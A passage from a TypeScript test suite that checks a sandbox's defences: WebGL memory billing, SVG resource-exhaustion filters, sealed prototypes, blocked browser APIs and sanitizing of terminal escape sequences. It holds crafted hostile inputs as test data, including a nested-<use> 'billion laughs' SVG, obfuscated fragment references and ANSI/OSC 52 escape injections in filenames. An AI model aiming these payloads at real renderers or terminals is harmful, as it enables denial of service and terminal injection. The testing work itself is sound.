          if (t === 0x8c8f && this._boundTf) return tfBindings.get(this._boundTf)?.get(idx) ?? null;
          return null;
        }
        deleteTexture(o) {
          if (this._deleted.has(o)) return; // GL spec: 2nd delete is a no-op!
          this._deleted.add(o);
        }
        deleteRenderbuffer(o) {
          if (this._deleted.has(o)) return;
          this._deleted.add(o);
        }
        deleteBuffer(o) {
          if (this._deleted.has(o)) return;
          this._deleted.add(o);
        }
        deleteFramebuffer() {}
        deleteVertexArray() {}
        deleteTransformFeedback() {}
        isTransformFeedback() { return false; }
      }
      class FakeImageBitmap {
        constructor(w, h) { this._w = w; this._h = h; this.closed = false; }
        get width() { return this._w; }
        get height() { return this._h; }
        close() { this.closed = true; }
      }
      class FakeCSSStyleSheet {
        replace() { return Promise.resolve(this); }
        replaceSync() {}
        insertRule() { return 0; }
        addRule() {}
      }
      globalThis.WebGL2RenderingContext = FakeGL2;
      globalThis.ImageBitmap = FakeImageBitmap;
      globalThis.CSSStyleSheet = FakeCSSStyleSheet;
      globalThis.createImageBitmap = () => Promise.resolve(new FakeImageBitmap(1024, 1024));

      const { installGraphicsAllocationGuards } = await import(${JSON.stringify(graphicsUrl)});
      let epoch = 1;
      const budgets = installGraphicsAllocationGuards({
        maxDim: 4096,
        maxLiveWebglBytes: 128 * 1024 * 1024,
        maxLiveGraphicsBytes: 64 * 1024 * 1024,
        asyncEpoch: { getEpoch: () => epoch },
      });

      // A. Double-delete texture/renderbuffer/buffer while container is bound MUST NOT drop VRAM budget.
      const gl = new FakeGL2();
      const fbo = gl.createFramebuffer();
      const tex = gl.createTexture();
      gl.bindTexture(0x0de1, tex);
      gl.texImage2D(0x0de1, 0, 0x8814 /* RGBA32F */, 1024, 1024, 0, 0x1908, 0x1406, null); // 16 MiB
      gl.bindFramebuffer(0x8d40, fbo);
      gl.framebufferTexture2D(0x8d40, 0x8ce0, 0x0de1, tex, 0);
      gl.bindFramebuffer(0x8d40, null);
      gl.deleteTexture(tex); // 1st delete while fbo unbound -> VRAM stays pinned
      assert.equal(budgets.webgl.liveBytes(), 16 * 1024 * 1024);
      gl.bindFramebuffer(0x8d40, fbo);
      gl.deleteTexture(tex); // 2nd delete while fbo bound -> must NOT release VRAM!
      assert.equal(budgets.webgl.liveBytes(), 16 * 1024 * 1024, "second deleteTexture must not bypass FBO retainer");
      gl.deleteFramebuffer(fbo);
      assert.equal(budgets.webgl.liveBytes(), 0, "deleting FBO must release retained texture VRAM");

      // Double-delete buffer after active transform feedback -> must NOT drop VRAM budget.
      const tf = gl.createTransformFeedback();
      const buf = gl.createBuffer();
      gl.bindTransformFeedback(0x8e22, tf);
      gl.bindBuffer(0x8892, buf);
      gl.bufferData(0x8892, 8 * 1024 * 1024, 0x88e4);
      gl.bindBufferBase(0x8c8e, 0, buf);
      gl._tfActive = true;
      gl.deleteBuffer(buf); // 1st delete during active TF -> remains retained
      assert.equal(budgets.webgl.liveBytes(), 8 * 1024 * 1024);
      gl._tfActive = false;
      gl.deleteBuffer(buf); // 2nd delete after endTransformFeedback -> GL no-op, must stay retained!
      assert.equal(budgets.webgl.liveBytes(), 8 * 1024 * 1024, "second deleteBuffer must not bypass TF retainer");
      gl.deleteTransformFeedback(tf);
      assert.equal(budgets.webgl.liveBytes(), 0);

      // B. WebGL2 generateMipmap with TEXTURE_BASE_LEVEL > 0 must bill mipchain from base level and cap single texture.
      const mipTex = gl.createTexture();
      gl.bindTexture(0x0de1, mipTex);
      gl.texParameteri(0x0de1, 0x813c /* TEXTURE_BASE_LEVEL */, 1);
      gl.texImage2D(0x0de1, 1, 0x8814 /* RGBA32F */, 1024, 1024, 0, 0x1908, 0x1406, null); // 16 MiB at level 1
      assert.equal(budgets.webgl.liveBytes(), 16 * 1024 * 1024);
      gl.generateMipmap(0x0de1);
      assert.equal(
        budgets.webgl.liveBytes(),
        16 * 1024 * 1024 + Math.ceil((16 * 1024 * 1024) / 3),
        "generateMipmap must charge mipchain bytes from TEXTURE_BASE_LEVEL=1",
      );
      gl.deleteTexture(mipTex);

      const maxTex = gl.createTexture();
      gl.bindTexture(0x0de1, maxTex);
      gl.texParameteri(0x0de1, 0x813c, 1);
      gl.texImage2D(0x0de1, 1, 0x8814 /* RGBA32F */, 2048, 2048, 0, 0x1908, 0x1406, null); // 64 MiB at level 1
      assert.throws(() => gl.generateMipmap(0x0de1), /per-texture limit/i, "64 MiB + mipchain must exceed single-texture cap");
      gl.deleteTexture(maxTex);

      // C. ImageBitmap.prototype & CSSStyleSheet.prototype must be sealed non-extensible against .then hijacking.
      assert.equal(Object.isExtensible(ImageBitmap.prototype), false, "ImageBitmap.prototype must be non-extensible");
      assert.equal(Object.isExtensible(CSSStyleSheet.prototype), false, "CSSStyleSheet.prototype must be non-extensible");
      assert.throws(() => { Object.defineProperty(ImageBitmap.prototype, "then", { value() {} }); }, TypeError);
      assert.throws(() => { Object.defineProperty(CSSStyleSheet.prototype, "then", { value() {} }); }, TypeError);
      console.log("PASS58_WEBGL_SEAL_OK");
    `;
    const run = spawnSync(process.execPath, ["--input-type=module", "-e", childScript], { encoding: "utf8", timeout: 15000 });
    assert.equal(run.status, 0, `Pass 58 WebGL/seal child test failed:\n${run.stderr}`);
    assert.match(run.stdout, /PASS58_WEBGL_SEAL_OK/);
  }

  // 4 & 5. SVG patternContentUnits, maskContentUnits, mask region bounds, mask oversized geometry, and -webkit-logical-* CSS aliases.
  {
    const { inspectSvgPayload } = await import("../../shared/graphics-budget.ts");
    const enc = (s: string) => new TextEncoder().encode(s);

    assert.equal(
      inspectSvgPayload(
        enc('<svg xmlns="http://www.w3.org/2000/svg" width="256" height="256"><defs><pattern id="p" width="1" height="1" patternContentUnits="objectBoundingBox"><rect width="1" height="1"/></pattern></defs><rect width="256" height="256" fill="url(#p)"/></svg>'),
      ).ok,
      false,
      "patternContentUnits=objectBoundingBox must be rejected",
    );
    assert.equal(
      inspectSvgPayload(
        enc('<svg xmlns="http://www.w3.org/2000/svg" width="256" height="256"><defs><pattern id="p" width="1" height="1" patternContentUnits="userSpaceOnUse"><rect width="16" height="16"/></pattern></defs><rect width="256" height="256" fill="url(#p)"/></svg>'),
      ).ok,
      true,
      "patternContentUnits=userSpaceOnUse must remain allowed",
    );
    assert.equal(
      inspectSvgPayload(
        enc('<svg xmlns="http://www.w3.org/2000/svg" width="256" height="256"><defs><mask id="m" maskContentUnits="objectBoundingBox"><rect width="1" height="1" fill="white"/></mask></defs><rect width="256" height="256" mask="url(#m)"/></svg>'),
      ).ok,
      false,
      "maskContentUnits=objectBoundingBox must be rejected",
    );
    assert.equal(
      inspectSvgPayload(
        enc('<svg xmlns="http://www.w3.org/2000/svg" width="256" height="256"><defs><mask id="m" width="100000" height="100000"><rect width="256" height="256" fill="white"/></mask></defs><rect width="256" height="256" mask="url(#m)"/></svg>'),
      ).ok,
      false,
      "unbounded <mask> objectBoundingBox region must be rejected",
    );
    assert.equal(
      inspectSvgPayload(
        enc('<svg xmlns="http://www.w3.org/2000/svg" width="256" height="256"><defs><mask id="m" width="1" height="1"><rect width="256" height="256" fill="white"/></mask></defs><rect width="100000" height="100000" mask="url(#m)"/></svg>'),
      ).ok,
      false,
      "oversized element geometry combined with <mask> must be rejected",
    );
    assert.equal(
      inspectSvgPayload(
        enc('<svg xmlns="http://www.w3.org/2000/svg" width="256" height="256"><defs><mask id="m" maskUnits="objectBoundingBox" maskContentUnits="userSpaceOnUse" width="1.2" height="1.2"><rect width="256" height="256" fill="white"/></mask></defs><rect width="256" height="256" mask="url(#m)"/></svg>'),
      ).ok,
      true,
      "bounded <mask> with userSpaceOnUse content must remain allowed",
    );
    for (const prop of [
      "-webkit-logical-width",
      "-webkit-logical-height",
      "-webkit-min-logical-width",
      "-webkit-min-logical-height",
      "-webkit-max-logical-width",
      "-webkit-max-logical-height",
    ]) {
      assert.equal(
        inspectSvgPayload(
          enc(`<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"><rect style="${prop}:16384px"/></svg>`),
        ).ok,
        false,
        `SVG inline style ${prop} must be rejected`,
      );
      assert.equal(
        inspectSvgPayload(
          enc(`<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"><style>rect{${prop}:16384px;}</style><rect/></svg>`),
        ).ok,
        false,
        `SVG <style> ${prop} must be rejected`,
      );
    }
  }

  // 6 & 7 & 8 & 9. clearInlineHandlers getter isolation, unblocked Promise API lockdown,
  // WindowProperties Reflect.set / Object.assign / __defineGetter__ / scrubBlockedProtos, and DOM seals.
  {
    const childScript = `
      import assert from "node:assert/strict";
      import {
        installUntrustedFrameSandbox,
        installScopedEventListeners,
        installGlobalDefineGuard,
        DEFAULT_BLOCKED_GLOBALS,
        BLOCKED_NAVIGATOR_GETTERS,
      } from ${JSON.stringify(frameUrl)};
      import { lockSandboxBuiltins } from ${JSON.stringify(strudelSandboxUrl)};

      // Verify newly blocked Promise/IPC APIs are in export lists.
      assert.ok(DEFAULT_BLOCKED_GLOBALS.includes("fetchLater"));
      for (const p of ["getInstalledRelatedApps", "setAppBadge", "clearAppBadge", "ink", "virtualKeyboard", "devicePosture"]) {
        assert.ok(BLOCKED_NAVIGATOR_GETTERS.includes(p), "missing blocked navigator prop: " + p);
      }

      // Install sandbox on synthetic Document/Element/ScreenOrientation and verify methods throw.
      class FakeDocument {
        get cookie() { return ""; }
        set cookie(_) {}
        hasStorageAccess() { return Promise.resolve(true); }
        requestStorageAccess() { return Promise.resolve(); }
        requestStorageAccessFor() { return Promise.resolve(); }
        exitFullscreen() { return Promise.resolve(); }
        webkitExitFullscreen() { return Promise.resolve(); }
        exitPointerLock() {}
      }
      class FakeElement {
        requestFullscreen() { return Promise.resolve(); }
        webkitRequestFullscreen() { return Promise.resolve(); }
        requestPointerLock() { return Promise.resolve(); }
      }
      class FakeScreenOrientation {
        lock() { return Promise.resolve(); }
      }
      // Let Node 22's lazy undici llhttp WebAssembly initialization settle before
      // installUntrustedFrameSandbox() deletes globalThis.WebAssembly.
      if (typeof fetch === "function") {
        try { await fetch("http://127.0.0.1:1", { signal: AbortSignal.timeout(50) }); } catch {}
      }
      await new Promise((r) => setTimeout(r, 50));
      globalThis.Document = FakeDocument;
      globalThis.Element = FakeElement;
      globalThis.ScreenOrientation = FakeScreenOrientation;
      globalThis.fetchLater = () => {};
      installUntrustedFrameSandbox({ label: "Pass58Frame" });
      assert.equal(globalThis.fetchLater, undefined);
      const fd = new FakeDocument();
      const fe = new FakeElement();
      const fso = new FakeScreenOrientation();
      for (const m of ["hasStorageAccess", "requestStorageAccess", "requestStorageAccessFor", "exitFullscreen", "webkitExitFullscreen", "exitPointerLock"]) {
        assert.throws(() => fd[m](), /disabled in Pass58Frame/);
      }
      for (const m of ["requestFullscreen", "webkitRequestFullscreen", "requestPointerLock"]) {
        assert.throws(() => fe[m](), /disabled in Pass58Frame/);
      }
      assert.throws(() => fso.lock(), /disabled in Pass58Frame/);

      // clearInlineHandlers must NEVER invoke untrusted getters installed on Document.prototype or document itself.
      class FakeET { addEventListener() {} removeEventListener() {} }
      class FakePerf extends FakeET {
        get onresourcetimingbufferfull() { return this._ortbf ?? null; }
        set onresourcetimingbufferfull(v) { this._ortbf = v; }
      }
      class FakeDocET extends FakeET {
        constructor() { super(); this._onclick = null; }
        get onclick() { return this._onclick; }
        set onclick(v) { this._onclick = v; }
      }
      const docInst = new FakeDocET();
      const fakeWin = {
        EventTarget: FakeET,
        Performance: FakePerf,
        Document: FakeDocET,
        document: docInst,
        onclick: null,
      };
      const scoped = installScopedEventListeners({ target: fakeWin, label: "Pass58Inline" });
      docInst.onclick = () => {};
      assert.equal(typeof docInst._onclick, "function");
      let protoGetterFired = 0;
      let ownGetterFired = 0;
      Object.defineProperty(FakeDocET.prototype, "onresourcetimingbufferfull", {
        configurable: false,
        get() { protoGetterFired++; return null; },
      });
      Object.defineProperty(docInst, "onclick", {
        configurable: false,
        get() { ownGetterFired++; return null; },
      });
      scoped.resetEpoch();
      assert.equal(protoGetterFired, 0, "clearInlineHandlers must not invoke untrusted prototype on* getter");
      assert.equal(ownGetterFired, 0, "clearInlineHandlers must not invoke untrusted own shadowing on* getter");
      assert.equal(docInst._onclick, null, "captured native onclick setter must still clear underlying handler");

      // installGlobalDefineGuard must block Reflect.set, Object.assign, __defineGetter__, __defineSetter__
      // on global prototypes (WindowProperties) and scrubBlockedProtos() must delete Symbol keys added via [[Set]].
      const fakeWindowProps = {};
      const fakeWindowProto = Object.create(fakeWindowProps);
      const fakeGlobal = Object.create(fakeWindowProto);
      const fakeObjProto = Object.create(Object.prototype);
      fakeObjProto.__defineGetter__ = Object.prototype.__defineGetter__;
      fakeObjProto.__defineSetter__ = Object.prototype.__defineSetter__;
      const fakeObject = {
        prototype: fakeObjProto,
        defineProperty: Object.defineProperty.bind(Object),
        defineProperties: Object.defineProperties.bind(Object),
        assign: Object.assign.bind(Object),
        seal: Object.seal.bind(Object),
        freeze: Object.freeze.bind(Object),
        preventExtensions: Object.preventExtensions.bind(Object),
        setPrototypeOf: Object.setPrototypeOf.bind(Object),
      };
      const fakeReflect = {
        defineProperty: Reflect.defineProperty.bind(Reflect),
        preventExtensions: Reflect.preventExtensions.bind(Reflect),
        set: Reflect.set.bind(Reflect),
        setPrototypeOf: Reflect.setPrototypeOf.bind(Reflect),
      };
      fakeGlobal.Object = fakeObject;
      fakeGlobal.Reflect = fakeReflect;
      const guard = installGlobalDefineGuard({ target: fakeGlobal, label: "Pass58Define" });
      guard.enable();

      const sym = Symbol("wpPersist");
      assert.equal(fakeReflect.set(fakeWindowProps, sym, 1), false, "Reflect.set on WindowProperties must return false");
      assert.throws(() => fakeObject.assign(fakeWindowProps, { [sym]: 1 }), /global prototypes/);
      assert.throws(() => fakeObjProto.__defineGetter__.call(fakeWindowProps, sym, () => 1), /global prototypes/);
      assert.throws(() => fakeObjProto.__defineSetter__.call(fakeWindowProps, sym, () => {}), /global prototypes/);

      // Direct [[Set]] bypasses Object/Reflect wrappers, so scrubBlockedProtos() must remove it on reset.
      fakeWindowProps[sym] = { leaked: true };
      assert.ok(Object.getOwnPropertyDescriptor(fakeWindowProps, sym), "direct [[Set]] added Symbol key");
      guard.scrubBlockedProtos();
      assert.equal(Object.getOwnPropertyDescriptor(fakeWindowProps, sym), undefined, "scrubBlockedProtos must remove added WindowProperties Symbol keys");

      // lockSandboxBuiltins must seal NamedNodeMap and core DOM prototypes when present.
      class FakeNamedNodeMap { item() { return null; } get length() { return 0; } }
      const sealTarget = {
        Object: Object,
        NamedNodeMap: FakeNamedNodeMap,
        ImageBitmap: class {},
        CSSStyleSheet: class {},
      };
      lockSandboxBuiltins({ target: sealTarget, includeIterators: false });
      assert.equal(Object.isExtensible(FakeNamedNodeMap.prototype), false, "NamedNodeMap.prototype must be sealed");
      console.log("PASS58_FRAME_OK");
    `;
    const run = spawnSync(process.execPath, ["--input-type=module", "-e", childScript], { encoding: "utf8", timeout: 15000 });
    assert.equal(run.status, 0, `Pass 58 frame child test failed:\n${run.stderr}`);
    assert.match(run.stdout, /PASS58_FRAME_OK/);

    // Verify hydra/main.ts captures NamedNodeMap.prototype.{length,item} and all 3 reused frames call scrubBlockedProtos().
    const hydraSrc = readFileSync(join(process.cwd(), "hydra", "main.ts"), "utf8");
    assert.match(hydraSrc, /_NamedNodeMapLengthGet/);
    assert.match(hydraSrc, /_NamedNodeMapItem/);
    assert.match(hydraSrc, /globalDefineGuard\.scrubBlockedProtos\(\)/);

    const strudelSrc = readFileSync(join(process.cwd(), "strudel", "main.ts"), "utf8");
    assert.match(strudelSrc, /globalDefineGuard\?\.scrubBlockedProtos\(\)/);

    const renderPageSrc = readFileSync(join(process.cwd(), "cli", "render-page", "main.ts"), "utf8");
    assert.match(renderPageSrc, /globalDefineGuard\?\.scrubBlockedProtos\(\)/);
    assert.match(renderPageSrc, /allowUntrustedContext:\s*\(\)\s*=>\s*\(evalExecutionActive \|\| inHostReverbCreate > 0 \|\| activeToneContext !== null\) && inQueryArcDepth === 0/);
    assert.match(renderPageSrc, /allowUntrustedRegistration:\s*\(\)\s*=>\s*\(evalExecutionActive \|\| inHostReverbCreate > 0 \|\| activeToneContext !== null\) && inQueryArcDepth === 0/);

    const browserSrc = readFileSync(join(process.cwd(), "cli", "browser.ts"), "utf8");
    assert.match(browserSrc, /hasStorageAccess/);
    assert.match(browserSrc, /requestFullscreen/);
    assert.match(browserSrc, /ScreenOrientation\.prototype/);
  }

  // 10. CLI terminal control-character / ANSI escape sanitization gaps.
  {
    const { sanitizeCliBlock } = await import("../../shared/sanitize.ts");
    const cleaned = sanitizeCliBlock("line1\x1b]52;c;dGVzdA==\x07\r\n\tline2\x9b31mRED\x9b0m");
    assert.equal(cleaned, "line1]52;c;dGVzdA==\n\tline231mRED0m");
    assert.equal(/[\x00-\x08\x0b-\x1f\x7f-\x9f]/.test(cleaned), false);

    // readNegative must reject RFC 2822 comments embedding ANSI escape sequences in `at`.
    const { readNegative } = await import("../samples.ts");
    const { createHash } = await import("node:crypto");
    const prevCacheDir = process.env.OMNISYNTH_CACHE_DIR;
    const tmpCache = mkdtempSync(join(tmpdir(), "omnisynth-pass58-cache-"));
    try {
      process.env.OMNISYNTH_CACHE_DIR = tmpCache;
      const testUrl = "https://example.invalid/pass58-neg-escape-test.wav";
      const hash = createHash("sha256").update(testUrl).digest("hex").slice(0, 32);
      const dir = join(tmpCache, "example.invalid");
      mkdirSync(dir, { recursive: true });
      const negPath = join(dir, `${hash}.missing.json`);
      writeFileSync(negPath, JSON.stringify({ status: 404, at: `${new Date().toISOString()} (\x1b[31mINJ\x1b[0m)` }));
      assert.equal(readNegative(testUrl), null, "readNegative must reject non-ISO-8601 `at` strings with RFC 2822 comments/escapes");
      writeFileSync(negPath, JSON.stringify({ status: 404, at: new Date().toISOString() }));
      const valid = readNegative(testUrl);
      assert.ok(valid && valid.status === 404, "readNegative must accept valid ISO-8601 UTC timestamps");
    } finally {
      if (prevCacheDir === undefined) delete process.env.OMNISYNTH_CACHE_DIR;
      else process.env.OMNISYNTH_CACHE_DIR = prevCacheDir;
      rmSync(tmpCache, { recursive: true, force: true });
    }

    // formatMixcheck must strip C0/C1 escape sequences from untrusted filenames and stem names.
    const { formatMixcheck } = await import("../mixcheck.ts");
    const fakeReport = {
      ok: true,
      scoringVersion: "1",
      file: "/tmp/evil\x1b[31m\x9b2Jtrack.wav",
      durationSec: 4,
      sampleRate: 48000,
      channels: 2,
      grid: { kind: "windows" as const, seconds: 2 },
      target: "headphones" as const,
      profile: "iphone" as const,
      scores: { overall: 90 },
      findings: [{ severity: "warn" as const, source: "stem\x1b[31m", message: "bad\x1b]52;c;x\x07msg", fixes: ["fix\x9b0m"] }],
      loudness: { integratedLufs: -14, truePeakDb: -1, samplePeakDb: -1, lra: 4, plr: 10, crestDb: 10, shortTermMaxLufs: -12 },
      bandShares: { sub: 0.2, low: 0.2, lowMid: 0.2, mid: 0.2, highMid: 0.1, high: 0.1 },
      tilt: { slopeDbPerOct: -4.5, lowDb: 0, mudDb: 0, harshDb: 0, airDb: 0 },
      stereo: { correlation: 0.9, monoLossDb: 0, bands: [] },
      lowEnd: { kickPunchDb: 8, sustainedShare: 0.2, kickBassOverlap: 0.1, kickStem: "kick\x1b[31m", bassStem: "bass\x9b0m" },
      stems: [
        {
          name: "lead\x1b]52;c;xx\x07",
          role: "lead/high" as const,
          roleFrom: "auto" as const,
          lufs: -18,
          centroidHz: 1500,
          decaySec: 0.2,
          bandShares: { sub: 0, low: 0, lowMid: 0.1, mid: 0.4, highMid: 0.3, high: 0.2 },
        },
      ],
      masking: [{ where: "bar 1", a: "a\x1b[31m", b: "b\x9b0m", overlap: 0.5, loHz: 200, hiHz: 500, louder: "a\x1b[31m" }],
      flams: [{ where: "bar 1", source: "snare\x1b[31m", count: 2, medianMs: 12, late: "hat\x9b0m" }],
      bandTimeline: [],
    } as unknown as Parameters<typeof formatMixcheck>[0];
    const formatted = formatMixcheck(fakeReport);
    assert.equal(/[\x00-\x08\x0b-\x1f\x7f-\x9f]/.test(formatted), false, "formatMixcheck must strip all C0/C1 control sequences");

    const cliMainSrc = readFileSync(join(process.cwd(), "cli", "main.ts"), "utf8");
    assert.match(cliMainSrc, /process\.stderr\.write\(`omnisynth: \$\{sanitizeCliText\(m\)\}\\n`\)/);
    assert.match(cliMainSrc, /sanitizeCliBlock\(text\(\)\)/);
    const cliListenSrc = readFileSync(join(process.cwd(), "cli", "listen.ts"), "utf8");
    assert.match(cliListenSrc, /sanitizeListenInline\(fallbackReason\)\.slice\(0, 160\)/);
  }
});

test("Pass 59: SVG #fragment canonicalization/EOF-url/symbol-downscale/skewX guards, WebGL 1D generateMipmap billing, Hydra TypedArray NDArray guard, FormData/FontFaceSet/document.fonts seals, Ditto base-URL binding, and render-host recordFailure bounds", async () => {
  const { readFileSync } = await import("node:fs");
  const { join } = await import("node:path");
  const { spawnSync } = await import("node:child_process");
  const { inspectSvgPayload } = await import("../../shared/graphics-budget.ts");
  const enc = (s: string) => new TextEncoder().encode(s);

  // 1. SVG local #fragment canonicalization differential (&#x09;/&#x0a;/&#x0d; and %XX) and CSS EOF-autoclosed url(.
  {
    let defs = '<g id="g0"><rect width="10" height="10"/></g>';
    for (let k = 1; k <= 12; k++) {
      defs += `<g id="g${k}">${`<use href="#g&#x09;${k - 1}"/>`.repeat(4)}</g>`;
    }
    const tabBillionLaughs = `<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"><defs>${defs}</defs><use href="#g&#x09;12"/></svg>`;
    const rTabUse = inspectSvgPayload(enc(tabBillionLaughs));
    assert.equal(rTabUse.ok, false, "must reject &#x09; tab character inside <use href='#...'> fragment");

    const pctSymbol = `<svg xmlns="http://www.w3.org/2000/svg" width="4096" height="4096"><defs><symbol id="s1" viewBox="0 0 0.0001 0.0001"><rect width="0.0001" height="0.0001"/></symbol></defs><use href="#%731" width="4096" height="4096"/></svg>`;
    const rPctSym = inspectSvgPayload(enc(pctSymbol));
    assert.equal(rPctSym.ok, false, "must reject percent-encoded <use href='#%731'> fragment");

    const tabPatternHref = `<svg xmlns="http://www.w3.org/2000/svg" width="4096" height="4096"><defs><pattern id="p1" patternUnits="userSpaceOnUse" width="8" height="8"><rect width="8" height="8"/></pattern><pattern id="p2" href="#p&#x09;1" width="0.05" height="0.05"/></defs><rect width="4096" height="4096" fill="url(#p2)"/></svg>`;
    assert.equal(inspectSvgPayload(enc(tabPatternHref)).ok, false, "must reject &#x09; inside <pattern href>");

    const tabUrlRef = `<svg xmlns="http://www.w3.org/2000/svg" width="4096" height="4096"><defs><pattern id="p1" patternUnits="userSpaceOnUse" width="8" height="8"><rect width="8" height="8"/></pattern></defs><g transform="scale(0.0001)"><rect width="4096" height="4096" fill="url('#p&#x09;1')"/></g></svg>`;
    assert.equal(inspectSvgPayload(enc(tabUrlRef)).ok, false, "must reject &#x09; inside CSS url('#...')");

    const pctUrlRef = `<svg xmlns="http://www.w3.org/2000/svg" width="4096" height="4096"><defs><pattern id="p1" patternUnits="userSpaceOnUse" width="8" height="8"><rect width="8" height="8"/></pattern></defs><g transform="scale(0.0001)"><rect width="4096" height="4096" fill="url(#%701)"/></g></svg>`;
    assert.equal(inspectSvgPayload(enc(pctUrlRef)).ok, false, "must reject %XX inside CSS url(#...)");

    const tabFeImage = `<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"><defs><g id="g0"><rect width="10" height="10"/></g><filter id="f1"><feImage href="#g&#x09;0"/></filter></defs><rect width="100" height="100" filter="url(#f1)"/></svg>`;
    assert.equal(inspectSvgPayload(enc(tabFeImage)).ok, false, "must reject &#x09; inside <feImage href>");

    // CSS Syntax Level 3 EOF auto-closed url(#p1 must still link #p1 into referencing-transform checks.
    const unclosedUrlRef = `<svg xmlns="http://www.w3.org/2000/svg" width="4096" height="4096"><defs><pattern id="p1" patternUnits="userSpaceOnUse" width="8" height="8"><rect width="8" height="8"/></pattern></defs><g transform="scale(0.0001)"><rect width="4096" height="4096" fill="url(#p1"/></g></svg>`;
    assert.equal(inspectSvgPayload(enc(unclosedUrlRef)).ok, false, "must enforce referencing-transform bounds on EOF-autoclosed url(#p1");

    const unclosedQuotedUrl = `<svg xmlns="http://www.w3.org/2000/svg" width="4096" height="4096"><defs><pattern id="p1" patternUnits="userSpaceOnUse" width="8" height="8"><rect width="8" height="8"/></pattern></defs><g transform="scale(0.0001)"><rect width="4096" height="4096" fill="url('#p1"/></g></svg>`;
    assert.equal(inspectSvgPayload(enc(unclosedQuotedUrl)).ok, false, "must enforce referencing-transform bounds on EOF-autoclosed url('#p1");

    // Benign clean local #id reference still succeeds.
    const benignSvg = `<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"><defs><pattern id="p1" patternUnits="userSpaceOnUse" width="16" height="16"><rect width="16" height="16"/></pattern></defs><rect width="100" height="100" fill="url(#p1)"/></svg>`;
    assert.equal(inspectSvgPayload(enc(benignSvg)).ok, true, "benign local #id pattern must remain allowed");
  }

  // 2. <symbol>/<use> viewBox downscaling must fold into propagatedMinScale for <pattern> micro-tile checks.
  {
    const symUseDownscale = `<svg xmlns="http://www.w3.org/2000/svg" width="4096" height="4096"><defs><pattern id="p1" patternUnits="userSpaceOnUse" width="8" height="8"><rect width="8" height="8"/></pattern><symbol id="s1" viewBox="0 0 65536 65536"><rect width="8192" height="8192" fill="url(#p1)"/></symbol></defs><use href="#s1" width="4" height="4"/></svg>`;
    assert.equal(inspectSvgPayload(enc(symUseDownscale)).ok, false, "must reject <use width=4> downscaling <symbol viewBox=65536> onto userSpaceOnUse pattern");

    const symOwnDimsDownscale = `<svg xmlns="http://www.w3.org/2000/svg" width="4096" height="4096"><defs><pattern id="p1" patternUnits="userSpaceOnUse" width="8" height="8"><rect width="8" height="8"/></pattern><symbol id="s1" width="4" height="4" viewBox="0 0 65536 65536"><rect width="8192" height="8192" fill="url(#p1)"/></symbol></defs><use href="#s1"/></svg>`;
    assert.equal(inspectSvgPayload(enc(symOwnDimsDownscale)).ok, false, "must reject <symbol width=4 viewBox=65536> downscaling onto userSpaceOnUse pattern");

    const nestedSvgUseDownscale = `<svg xmlns="http://www.w3.org/2000/svg" width="4096" height="4096"><defs><pattern id="p1" patternUnits="userSpaceOnUse" width="8" height="8"><rect width="8" height="8"/></pattern><svg id="innerSvg" width="4096" height="4096" viewBox="0 0 65536 65536"><rect width="8192" height="8192" fill="url(#p1)"/></svg></defs><use href="#innerSvg" width="4" height="4"/></svg>`;
    assert.equal(inspectSvgPayload(enc(nestedSvgUseDownscale)).ok, false, "must reject <use width=4> overriding nested <svg viewBox=65536> onto userSpaceOnUse pattern");
  }

  // 3. inspectSvgTransformAttr skewX/skewY must update cumMinScale against pattern tile collapse.
  {
    const skewPattern = `<svg xmlns="http://www.w3.org/2000/svg" width="4096" height="4096"><defs><pattern id="p1" patternUnits="userSpaceOnUse" width="8" height="8"><rect width="8" height="8"/></pattern></defs><g transform="skewX(89)"><rect width="4096" height="4096" fill="url(#p1)"/></g></svg>`;
    assert.equal(inspectSvgPayload(enc(skewPattern)).ok, false, "must reject skewX(89) collapsing userSpaceOnUse pattern below minimum tile size");

    const skewPatTransform = `<svg xmlns="http://www.w3.org/2000/svg" width="4096" height="4096"><defs><pattern id="p1" patternUnits="userSpaceOnUse" patternTransform="skewY(89)" width="8" height="8"><rect width="8" height="8"/></pattern></defs><rect width="4096" height="4096" fill="url(#p1)"/></svg>`;
    assert.equal(inspectSvgPayload(enc(skewPatTransform)).ok, false, "must reject patternTransform=skewY(89) collapsing pattern tile below minimum size");

    const mildSkewPattern = `<svg xmlns="http://www.w3.org/2000/svg" width="256" height="256"><defs><pattern id="p1" patternUnits="userSpaceOnUse" width="16" height="16"><rect width="16" height="16"/></pattern></defs><g transform="skewX(30)"><rect width="256" height="256" fill="url(#p1)"/></g></svg>`;
    assert.equal(inspectSvgPayload(enc(mildSkewPattern)).ok, true, "mild skewX(30) with 16x16 pattern must remain allowed");
  }

  // 4. WebGL generateMipmap must bill exact 1D-aspect-ratio mip chains (4096x1x64 TEXTURE_2D_ARRAY = ~2x baseBytes, not 1.33x).
  {
    const webglScript = `
      import assert from "node:assert/strict";
      import { installGraphicsAllocationGuards, MAX_WEBGL_SINGLE_ALLOC_BYTES } from "./shared/graphics-budget.ts";

      const TEXTURE_2D_ARRAY = 0x8c1a;
      const TEXTURE_BINDING_2D_ARRAY = 0x8c1d;
      const RGBA32F = 0x8814;
      const RGBA = 0x1908;
      const FLOAT = 0x1406;
      const TEXTURE_BASE_LEVEL = 0x813c;

      class FakeWebGL2RenderingContext {
        constructor() { this._boundArr = null; this._bound2d = null; }
        createTexture() { return { id: Math.random() }; }
        bindTexture(t, tex) {
          if (t === TEXTURE_2D_ARRAY) this._boundArr = tex;
          if (t === 0x0de1) this._bound2d = tex;
        }
        getParameter(p) {
          if (p === TEXTURE_BINDING_2D_ARRAY) return this._boundArr;
          if (p === 0x8069) return this._bound2d;
          return null;
        }
        getTexParameter(_t, p) { return p === TEXTURE_BASE_LEVEL ? 0 : 0; }
        texImage2D() {}
        texImage3D() {}
        generateMipmap() {}
        deleteTexture() {}
      }
      globalThis.WebGL2RenderingContext = FakeWebGL2RenderingContext;
      const guards = installGraphicsAllocationGuards({ maxSurfaceDim: 4096 });
      const gl = new FakeWebGL2RenderingContext();
      const tex = gl.createTexture();
      gl.bindTexture(TEXTURE_2D_ARRAY, tex);
      // 4096 * 1 * 64 * 16 B = 4,194,304 B base; exact mip chain = 8,387,584 B (~2x, not 1.333x = 5,592,406 B).
      gl.texImage3D(TEXTURE_2D_ARRAY, 0, RGBA32F, 4096, 1, 64, 0, RGBA, FLOAT, null);
      assert.equal(guards.webgl.liveBytes(), 4_194_304);
